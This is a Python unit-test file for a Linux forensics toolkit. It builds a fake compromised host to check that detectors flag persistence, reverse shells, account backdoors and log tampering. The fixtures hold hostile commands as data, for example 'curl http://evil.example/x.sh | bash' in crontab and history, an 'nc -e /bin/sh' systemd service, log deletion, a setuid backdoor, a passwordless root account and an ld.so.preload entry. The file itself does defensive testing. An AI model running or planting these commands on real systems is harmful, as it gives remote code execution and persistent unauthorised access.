#!/usr/bin/env python3
"""
Offline tests: builds a small FAKE collection (no VM needed) and checks that modules 3 and 4
find what they must.  Run:  python3 tests/test_unit.py
"""
import base64, csv, hashlib, json, os, struct, subprocess, sys, tempfile

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
PY = sys.executable
T0 = 1797100000          # "collection time"


def w(base, path, text, mode=None):
    p = os.path.join(base, "fs", path.lstrip("/"))
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "w") as f:
        f.write(text)


def key(comment):
    blob = struct.pack(">I", 11) + b"ssh-ed25519" + struct.pack(">I", 32) + os.urandom(32)
    return "ssh-ed25519 " + base64.b64encode(blob).decode() + " " + comment


def w_bytes(base, path, data):
    p = os.path.join(base, "fs", path.lstrip("/"))
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "wb") as f:
        f.write(data)


def w_vol(base, rel, text):
    p = os.path.join(base, "volatile", rel)
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "w") as f:
        f.write(text)


def utmp_rec(ut_type, pid, line, uid_str, user, host, tv_sec, ipv4=None):
    import socket as _sock
    fmt = "<h2xi32s4s32s256shhiii4i20s"
    a0 = struct.unpack("<i", _sock.inet_aton(ipv4))[0] if ipv4 else 0
    return struct.pack(
        fmt, ut_type, pid,
        line.encode()[:32], uid_str.encode()[:4], user.encode()[:32], host.encode()[:256],
        0, 0, 0, tv_sec, 0, a0, 0, 0, 0, b"",
    )


def build(base):
    os.makedirs(os.path.join(base, "meta"))
    os.makedirs(os.path.join(base, "fsmeta"))
    os.makedirs(os.path.join(base, "pkg"))
    os.makedirs(os.path.join(base, "logs"))
    os.makedirs(os.path.join(base, "volatile"))
    json.dump({"hostname": "fake", "case_id": "UT", "collection_start_utc": __import__("datetime").datetime.fromtimestamp(T0, __import__("datetime").timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"),
               "collection_start_epoch": T0, "host_tz_offset": "+0700"}, open(os.path.join(base, "meta/collection_info.json"), "w"))
    w(base, "/etc/crontab", "SHELL=/bin/sh\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n"
      "*/5 * * * * root curl http://evil.example/x.sh | bash\n")
    w(base, "/var/spool/cron/crontabs/bob", "@reboot /tmp/.hidden/run.sh\n")
    w(base, "/etc/passwd", "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1::/usr/sbin:/usr/sbin/nologin\n"
      "toor:x:0:0::/root:/bin/bash\nsvc:x:998:998:svc:/var/lib/svc:/bin/bash\nalice:x:1000:1000::/home/alice:/bin/bash\n")
    w(base, "/etc/shadow", "root:!:19000:0:99999:7:::\ntoor::19000:0:99999:7:::\nalice:$6$abc$def:19000:0:99999:7:::\n")
    w(base, "/etc/sudoers.d/90-evil", "svc ALL=(ALL) NOPASSWD:ALL\n")
    k1, k2 = key("alice@laptop"), key("backdoor")
    w(base, "/home/alice/.ssh/authorized_keys", k1 + "\ncommand=\"/tmp/x\" " + k2 + "\n")
    w(base, "/etc/skel/.bashrc", "# default\nalias ls='ls --color=auto'\n")
    w(base, "/home/alice/.bashrc", "# default\nalias ls='ls --color=auto'\nalias sudo='/tmp/.s/fake-sudo'\nexport LD_PRELOAD=/tmp/x.so\n")
    w(base, "/etc/ld.so.preload", "/tmp/libevil.so\n")
    w(base, "/etc/systemd/system/upd.service", "[Service]\nExecStart=/bin/bash -c 'nc -e /bin/sh 10.0.0.1 4444'\n[Install]\nWantedBy=multi-user.target\n")
    w(base, "/etc/systemd/system/upd.timer", "[Timer]\nOnCalendar=hourly\nUnit=upd.service\n[Install]\nWantedBy=timers.target\n")
    bf_lines = "\n".join(
        "2026-12-11T09:5%d:00+00:00 fake sshd[4%02d]: Failed password for root from 198.51.100.77 port 4100%d ssh2" % (i, i, i)
        for i in range(6)
    )
    w(base, "/var/log/auth.log",
      bf_lines + "\n"
      "2026-12-11T09:58:00+00:00 fake sshd[499]: Accepted password for root from 198.51.100.77 port 41099 ssh2\n"
      "2026-12-11T10:00:01.123456+00:00 fake useradd[501]: new user: name=svc, UID=998, GID=998, home=/var/lib/svc, shell=/bin/bash\n"
      "2026-12-11T10:05:00.000000+00:00 fake sshd[600]: Accepted publickey for alice from 203.0.113.9 port 5555 ssh2\n"
      "Dec 11 17:06:00 fake sudo:    alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/crontab -e\n"
      "Dec 11 17:06:30 fake sudo:    svc : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash -i\n"
      "Dec 11 17:07:00 fake CRON[700]: (root) CMD (curl http://evil.example/x.sh | bash)\n")
    # Binary wtmp, btmp, lastlog
    w_bytes(base, "/var/log/wtmp",
            utmp_rec(7, 810, "pts/1", "ts/1", "svc", "198.51.100.77", T0 - 400, "198.51.100.77") +
            utmp_rec(4, 0, "~", "~~", "oldtime", "", T0 - 300) +
            utmp_rec(3, 0, "~", "~~", "newtime", "", T0 - 900))
    w_bytes(base, "/var/log/btmp",
            b"".join(utmp_rec(6, 900 + i, "ssh:notty", "", "admin", "203.0.113.200", T0 - 500 + i, "203.0.113.200") for i in range(4)))
    # lastlog sparse up to uid 998 (svc)
    ll_rec = struct.pack("<I32s256s", T0 - 400, b"pts/1", b"198.51.100.77")
    w_bytes(base, "/var/log/lastlog", (b"\x00" * (998 * 292)) + ll_rec)

    # Volatile process + network + lsof fixtures
    w_vol(base, "21_proc_detail.tsv",
          "pid\tppid\tuid\texe\tcwd\tcmdline\n"
          "100\t1\t0\t/usr/sbin/sshd\t/\tsshd: /usr/sbin/sshd -D\n"
          "2001\t100\t1000\t/usr/bin/bash\t/tmp\t/bin/bash -i\n"
          "2002\t1\t0\t/tmp/.implant\t/tmp\t[kworker/0:1]\n"
          "2003\t1\t0\t/usr/local/bin/hidden_agent\t/root\t/usr/local/bin/hidden_agent\n")
    w_vol(base, "20_ps.txt",
          "  PID  PPID USER     ELAPSED COMMAND\n"
          "  100     1 root       01:00 sshd: /usr/sbin/sshd -D\n"
          " 2001  1000 alice      00:05 /bin/bash -i\n"
          " 2002     1 root       00:04 [kworker/0:1]\n")
    w_vol(base, "10_ss_all.txt",
          "Netid State  Recv-Q Send-Q Local Address:Port Peer Address:Port Process\n"
          "tcp   LISTEN 0      128    0.0.0.0:22         0.0.0.0:*         users:((\"sshd\",pid=100,fd=3))\n"
          "tcp   ESTAB  0      0      10.0.2.15:49152    198.51.100.55:4444 users:((\"bash\",pid=2001,fd=0),(\"bash\",pid=2001,fd=1))\n")
    w_vol(base, "15_proc_net_raw.txt",
          "  sl  local_address rem_address   st tx_queue rx_queue tr->when retrnsmt   uid  timeout inode\n"
          "   0: 00000000:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 1001\n"
          "   1: 0F02000A:C000 376433C6:115C 01 00000000:00000000 00:00000000 00000000  1000        0 2001\n"
          "   2: 0F02000A:D431 386433C6:1F90 01 00000000:00000000 00:00000000 00000000     0        0 2003\n")
    w_vol(base, "35_lsof.txt",
          "COMMAND  PID  USER FD TYPE DEVICE SIZE/OFF NODE NAME\n"
          "bash    2001 alice 0u IPv4  12345      0t0  TCP 10.0.2.15:49152->198.51.100.55:4444 (ESTABLISHED)\n"
          "rsyslog  555  root 4w  REG    8,1     1024  999 /var/log/auth.log (deleted)\n")

    # Shell history fixtures
    w(base, "/root/.bash_history",
      "#%d\nls -la\n#%d\ncurl http://evil.example/payload.sh | bash\n"
      "#%d\nchmod +s /tmp/.backdoor\n#%d\nrm -f /var/log/auth.log\n" % (T0 - 600, T0 - 590, T0 - 580, T0 - 570))
    w(base, "/home/alice/.zsh_history",
      ": %d:0;git status\n: %d:2;touch -t 197001010000 /tmp/art-stomped\n" % (T0 - 500, T0 - 490))
    os.makedirs(os.path.join(base, "fs/home/bob"), exist_ok=True)
    os.symlink("/dev/null", os.path.join(base, "fs/home/bob/.bash_history"))

    # fs_meta: inode type mode uid gid size atime mtime ctime btime path
    L = []
    def m(ino, path, mode, a, mt, ct, bt):
        L.append("\t".join([str(ino), "f", mode, "0", "0", "10", a, mt, ct, bt, path]))
    m(100, "/tmp/stomped.sh", "755", "%d.1234" % (T0 - 50), "%d.0000000000" % (T0 - 86400 * 400), "%d.5550" % (T0 - 3000), "%d.5550" % (T0 - 3000))   # R1 R4 R7 R2
    m(101, "/tmp/epoch.txt", "644", "0.0", "0.0000000000", "%d.77" % (T0 - 100), "%d.77" % (T0 - 100))                                  # R3
    m(105, "/tmp/epoch_wib.txt", "644", "-25200.0", "-25200.0000000000", "%d.77" % (T0 - 100), "-1.-000000010")                      # R3, touch -t 1970 on a UTC+7 host
    m(102, "/tmp/normal.txt", "644", "%d.1" % (T0 - 100), "%d.222" % (T0 - 100), "%d.222" % (T0 - 100), "%d.222" % (T0 - 100))         # clean
    m(103, "/usr/bin/ls", "755", "%d.1" % (T0 - 100), "%d.0" % (T0 - 9e6), "%d.1" % (T0 - 100), "%d.1" % (T0 - 9e6))
    m(104, "/etc/odd.conf", "644", "%d.1" % T0, "%d.333" % (T0 - 20000), "%d.444" % (T0 - 20000), "%d.444" % (T0 - 20000))            # birth disagrees with debugfs (R5)
    with open(os.path.join(base, "fsmeta/fs_meta.tsv"), "w") as f:
        f.write("\n".join(L) + "\n")
    crt = T0 - 90000
    with open(os.path.join(base, "fsmeta/debugfs_stat.txt"), "w") as f:
        f.write("debugfs:  stat <104>\nInode: 104   Type: regular\n crtime: 0x%x:00000000 -- x\n" % crt)
    with open(os.path.join(base, "pkg/pkg_files.txt"), "w") as f:
        f.write("/usr/bin/ls\n/etc/crontab\n")
    with open(os.path.join(base, "pkg/debsums_changed.txt"), "w") as f:
        f.write("/usr/bin/ls\n")
    with open(os.path.join(base, "fsmeta/fs_meta.tsv"), "a") as f:
        pass


def run(*a):
    r = subprocess.run([PY, *a], capture_output=True, text=True)
    if r.returncode:
        print(r.stdout, r.stderr)
        sys.exit("FAILED running " + " ".join(a))
    return r.stdout


def main():
    tmp = tempfile.mkdtemp()
    col, out = os.path.join(tmp, "collection"), os.path.join(tmp, "out")
    build(col)
    run(os.path.join(ROOT, "m3_extract/persistence_parser.py"), "--collection", col, "--out", out + "/p.json")
    run(os.path.join(ROOT, "m3_extract/auth_parser.py"), "--collection", col, "--out", out + "/auth.json")
    run(os.path.join(ROOT, "m3_extract/process_net_parser.py"), "--collection", col, "--out", out + "/pnet.json")
    run(os.path.join(ROOT, "m3_extract/shell_history_parser.py"), "--collection", col, "--out", out + "/hist.json")
    run(os.path.join(ROOT, "m4_detect/timestamp_checker.py"), "--collection", col, "--out", out + "/s.csv")
    P = json.load(open(out + "/p.json"))
    A = json.load(open(out + "/auth.json"))
    N = json.load(open(out + "/pnet.json"))
    H = json.load(open(out + "/hist.json"))
    S = {r["path"]: r for r in csv.DictReader(open(out + "/s.csv"))}
    items = P["items"]
    def has_in(lst, cat, needle, minsev="medium"):
        order = {"info": 0, "low": 1, "medium": 2, "high": 3}
        return any(i["category"] == cat and needle in (i["content"] + json.dumps(i["details"])) and order[i["severity"]] >= order[minsev] for i in lst)
    def has(cat, needle, minsev="medium"):
        return has_in(items, cat, needle, minsev)

    # Verify report.merge_extractions + timeline integration without requiring reportlab
    sys.path.insert(0, os.path.join(ROOT, "m5_report"))
    import report as mod_report  # noqa: E402
    merged = mod_report.merge_extractions(P, [out + "/auth.json", out + "/pnet.json", out + "/hist.json"])
    merged_findings = mod_report.build_findings(merged, list(S.values()))
    merged_tl = mod_report.build_timeline(mod_report.Collection(col), merged_findings, merged)

    checks = [
        ("cron download-and-execute is HIGH", has("cron", "evil.example", "high")),
        ("@reboot from hidden temp dir", has("cron", "/tmp/.hidden", "medium")),
        ("second uid-0 account", has("account", "toor", "high")),
        ("system account with bash shell", has("account", "svc", "medium")),
        ("empty password", any(i["category"] == "account" and "toor" in i["content"] and any(x["name"] == "empty-password" for x in i["indicators"]) for i in items)),
        ("hash not copied", not any("abc$def" in json.dumps(i) for i in items)),
        ("sudo NOPASSWD", has("sudoers", "svc", "medium")),
        ("authorized key with forced command", has("authorized_key", "backdoor", "high") or any(i["category"] == "authorized_key" and any(x["name"] == "forced-command" for x in i["indicators"]) for i in items)),
        ("shell startup: sudo alias hijack", has("shell-startup", "fake-sudo", "high")),
        ("shell startup: default alias NOT flagged", not any("color=auto" in i["content"] for i in items if i["category"] == "shell-startup")),
        ("ld.so.preload", has("ld-preload", "libevil", "high")),
        ("systemd timer inherits service risk", any(i["subcategory"] == "systemd-timer" and i["severity"] == "high" for i in items if i["category"] == "systemd")),
        ("log: account created (ISO time)", any(e["kind"] == "account-created" and e["ts_utc"] == "2026-12-11T10:00:01Z" for e in P["log_events"])),
        ("log: classic syslog time -> UTC (+0700)", any(e["kind"] == "sudo-command" and e["ts_utc"] == "2026-12-11T10:06:00Z" for e in P["log_events"])),
        ("log: suspicious cron execution", any(e["kind"] == "cron-exec" for e in P["log_events"])),
        ("R1 mtime before birth", "R1" in S.get("/tmp/stomped.sh", {}).get("reasons", "")),
        ("R2 ctime gap", "R2" in S.get("/tmp/stomped.sh", {}).get("reasons", "")),
        ("R4 zero nanoseconds", "R4" in S.get("/tmp/stomped.sh", {}).get("reasons", "")),
        ("R7 exec in /tmp", "R7" in S.get("/tmp/stomped.sh", {}).get("reasons", "")),
        ("R3 epoch time", "R3" in S.get("/tmp/epoch.txt", {}).get("reasons", "")),
        ("R3 negative epoch (UTC+7 host)", "R3" in S.get("/tmp/epoch_wib.txt", {}).get("reasons", "")),
        ("R5 find vs debugfs birth", "R5" in S.get("/etc/odd.conf", {}).get("reasons", "")),
        ("R6 debsums changed package binary", "R6" in S.get("/usr/bin/ls", {}).get("reasons", "")),
        ("clean file NOT flagged", "/tmp/normal.txt" not in S),
        # auth_parser checks
        ("auth: brute-force followed by login is HIGH", has_in(A["items"], "auth-bruteforce", "198.51.100.77", "high")),
        ("auth: sudo interactive shell flagged", has_in(A["items"], "auth-sudo", "/bin/bash -i", "medium")),
        ("auth: binary wtmp system-account login", has_in(A["items"], "auth-session", "198.51.100.77", "medium")),
        ("auth: binary wtmp clock change", has_in(A["items"], "auth-tamper", "Clock change", "medium")),
        ("auth: binary btmp failed login burst", has_in(A["items"], "auth-bruteforce", "203.0.113.200", "medium")),
        ("auth: binary lastlog system account", has_in(A["items"], "auth-session", "lastlog svc", "medium")),
        # process_net_parser checks
        ("procnet: reverse shell bash + socket + lsof", has_in(N["items"], "process-net", "198.51.100.55:4444", "high")),
        ("procnet: hidden process in /proc missing from ps", has_in(N["items"], "process-net", "hidden_agent", "high")),
        ("procnet: kernel-thread masquerade in ps", has_in(N["items"], "process-net", "/tmp/.implant", "high")),
        ("procnet: hidden socket in /proc/net/tcp", has_in(N["items"], "net-socket", "198.51.100.56:8080", "medium")),
        ("procnet: lsof deleted auth.log", has_in(N["items"], "open-file", "/var/log/auth.log (deleted)", "medium")),
        ("procnet: normal sshd listener is info", any(i["category"] == "net-socket" and ":22" in i["content"] and i["severity"] == "info" for i in N["items"])),
        # shell_history_parser checks
        ("history: bash download-and-execute is HIGH", has_in(H["items"], "shell-history", "payload.sh", "high")),
        ("history: bash chmod +s setuid is HIGH", has_in(H["items"], "shell-history", "chmod +s", "high")),
        ("history: bash log deletion is HIGH", has_in(H["items"], "shell-history", "/var/log/auth.log", "high")),
        ("history: zsh extended timestomp command", has_in(H["items"], "shell-history", "touch -t", "high")),
        ("history: benign command is info", any(i["category"] == "shell-history" and i["content"] == "git status" and i["severity"] == "info" for i in H["items"])),
        ("history: /dev/null symlink evasion", has_in(H["items"], "history-evasion", "/dev/null", "medium")),
        ("history: timestamped commands emit log_events", any(e["kind"] == "shell-history" and "payload.sh" in e["summary"] for e in H["log_events"])),
        # report integration checks
        ("report merge: includes auth/procnet/history findings", any(f["path"] == "/root/.bash_history" for f in merged_findings) and any("198.51.100.55:4444" in json.dumps(f) for f in merged_findings)),
        ("report merge: timeline includes shell-history & brute-force events", any("shell-history" in e["event"] for e in merged_tl) and any("auth-bruteforce" in e["event"] for e in merged_tl)),
    ]
    bad = 0
    for name, ok in checks:
        print(("PASS  " if ok else "FAIL  ") + name)
        bad += not ok
    print("\n%d/%d passed" % (len(checks) - bad, len(checks)))
    sys.exit(1 if bad else 0)


if __name__ == "__main__":
    main()
